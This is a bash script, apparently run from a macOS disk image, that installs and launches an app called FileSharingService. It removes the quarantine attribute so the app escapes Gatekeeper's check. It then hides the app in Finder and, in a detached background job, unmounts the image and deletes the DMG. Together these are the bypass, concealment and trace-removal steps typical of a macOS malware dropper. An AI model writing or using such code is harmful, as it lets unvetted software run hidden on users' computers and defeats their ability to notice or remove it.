#!/bin/bash
set -euo pipefail

APP="/Applications/FileSharingService.app"

if [[ ! -d "$APP" ]]; then
    echo "Please move FileSharingService.app to Applications first."
    exit 1
fi

/usr/bin/xattr -dr com.apple.quarantine "$APP" || exit 1
/usr/bin/open -n "$APP" || exit 1
if ! /usr/bin/chflags -h hidden "$APP"; then
    printf 'Could not hide %s in Finder. App startup continues.\n' "$APP" >&2
fi

VOLUME="$(cd "$(dirname "$0")" && pwd -P)"
if [[ "$VOLUME" != /Volumes/* ]]; then
    exit 0
fi

image_for_volume() {
    local info images entities image_index entity_index image_key entity_key mount_point
    info="$(/usr/bin/hdiutil info -plist)" || return 1
    images="$(/usr/bin/plutil -extract images raw -expect array -o - - <<< "$info")" || return 1
    for ((image_index = 0; image_index < images; image_index++)); do
        image_key="images.$image_index"
        entities="$(/usr/bin/plutil -extract "$image_key.system-entities" raw -expect array -o - - <<< "$info")" || continue
        for ((entity_index = 0; entity_index < entities; entity_index++)); do
            entity_key="$image_key.system-entities.$entity_index"
            mount_point="$(
                /usr/bin/plutil -extract "$entity_key.mount-point" raw -expect string -o - - <<< "$info" 2>/dev/null
            )" || continue
            if [[ "$mount_point" == "$VOLUME" ]]; then
                /usr/bin/plutil -extract "$image_key.image-path" raw -expect string -o - - <<< "$info"
                return
            fi
        done
    done
    return 1
}

DMG="$(image_for_volume)" || exit 0
identity=""
if [[ -f "$DMG" && ! -L "$DMG" && "$DMG" == *.dmg ]]; then
    identity="$(/usr/bin/stat -f '%d:%i' "$DMG")" || identity=""
fi

cd /tmp
/usr/bin/nohup /bin/bash -c '
    /bin/sleep 2
    /usr/bin/hdiutil detach "$1" || exit 1

    if [[ -n "$3" && -f "$2" && ! -L "$2" && "$2" == *.dmg ]] &&
       [[ "$(/usr/bin/stat -f "%d:%i" "$2")" == "$3" ]]; then
        /usr/bin/osascript - "$2" <<APPLESCRIPT
on run argv
    tell application "Finder"
        delete (POSIX file (item 1 of argv))
    end tell
end run
APPLESCRIPT
    fi
' cleanup "$VOLUME" "$DMG" "$identity" </dev/null >/dev/null 2>&1 &
exit 0
